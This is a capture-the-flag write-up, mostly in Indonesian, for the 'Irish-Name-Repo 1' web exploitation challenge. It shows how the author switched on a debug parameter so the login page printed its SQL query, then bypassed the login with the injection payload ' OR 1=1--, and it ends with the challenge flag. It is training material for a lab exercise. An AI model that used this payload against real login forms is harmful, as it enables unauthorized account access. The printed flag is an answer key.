# Irish-Name-Repo 1

> **Description**: Do you think you can log us in? Try to see if you can login!

## Overview

| Property       | Detail                                                                                 |
| -------------- | -------------------------------------------------------------------------------------- |
| Author         | Chris Hensler                                                                          |
| Year           | 2019                                                                                   |
| Category       | `Web Exploitation`                                                                     |
| Difficulty     | Medium                                                                                 |
| Challenge link | [Click me](https://learn.cylabacademy.org/library/80?page=1&search=iri&workspace=true) |


## Initial Reconnaissance

Website memiliki halaman `Admin Login` sebagai berikut yang memerlukan `username:password`.

![1](./images/Screenshot_2026-12-10_09-03-44.png)

Selain itu terdapat juga halaman `Support` sebagai berikut:

![2](./images/Screenshot_2026-12-10_09-05-26.png)

Berdasarkan pesan dari `Support` berikut, pada urutan pertama ada percakapan antara user dan admin, dimana user mengeluhkan bahwa ia tidak bisa menambahkan orang favoritnya dan malah mendapatkan SQL Error, alasannya O'Brien adalah orang Amerika sedangkan Irish sebutan untuk orang Irlandia

```text
User: Hi. I tried adding my favorite Irish person, Conan O'Brien. But I keep getting something called a SQL Error
Admin: That's because Conan O'Brien is American.
```

Setelah itu saya mencoba untuk melakukan login dengan menggunakan kredensial `botnet:123`, lalu server meresponse sebagai berikut

```text
HTTP/1.1 200 OK
Date: Thu, 10 Dec 2026 02:17:09 GMT
Server: Apache/2.4.68 (Debian)
X-Powered-By: PHP/8.3.33
Content-Length: 22
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8

<h1>Login failed.</h1>
```

Disini website dibangun diatas bahasa PHP dan menggunakan apache debian sebagai web server nya. Selanjutnya saya menangkap `POST` request ketika login dan saya mendapatkan valuenya sebagai berikut:

```text
username=botnet&password=123&debug=0
```

Terdapat key `debug=0`, lalu ketika saya modifikasi request `debug` menjadi `debug=1`, response server menampilkan query SQL

```text
HTTP/1.1 200 OK
Date: Thu, 10 Dec 2026 02:24:09 GMT
Server: Apache/2.4.68 (Debian)
X-Powered-By: PHP/8.3.33
Vary: Accept-Encoding
Content-Length: 154
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8

<pre>username: botnet
password: 123
SQL query: SELECT * FROM users WHERE name=&#039;botnet&#039; AND password=&#039;123&#039;
</pre><h1>Login failed.</h1>
```

## Vulnerability
Terdapat 2 letak kerentanan pada website ini, yaitu:

### 1. Debug Parameter
Debug parameter yang aktif dilingkungan produksi sehingga bisa dimanfaatkan untuk mengecek Query SQL yang dijalankan oleh Server

### 2. Input Non Validated - SQL Injection 
Pada saat login, backend menjalankan query dengan cara berikut:

```SQL
SELECT * FROM users WHERE name=&#039;botnet&#039; AND password=&#039;123&#039;
```

Lalu saya tes untuk menggunakan tanda `'` pada password dan server tidak memvalidasi permintaan saya. Sehingga ini bisa dimanfaatkan untuk masuk sebagai `admin`, bukti ini diperkuat pada halaman `support` dimana hanya `admin` saja yang login pada website ini

## Exploitation

Login menggunakan kredensial berikut:

```text
username=admin
password='OR 1=1--' -> Payload SQLI 
```

Setelah itu send ke server dan flagnya akan muncul

![3](./images/Screenshot_2026-12-10_10-07-22.png)

**Flag**: academy{s0m3_SQL_3ae1647e}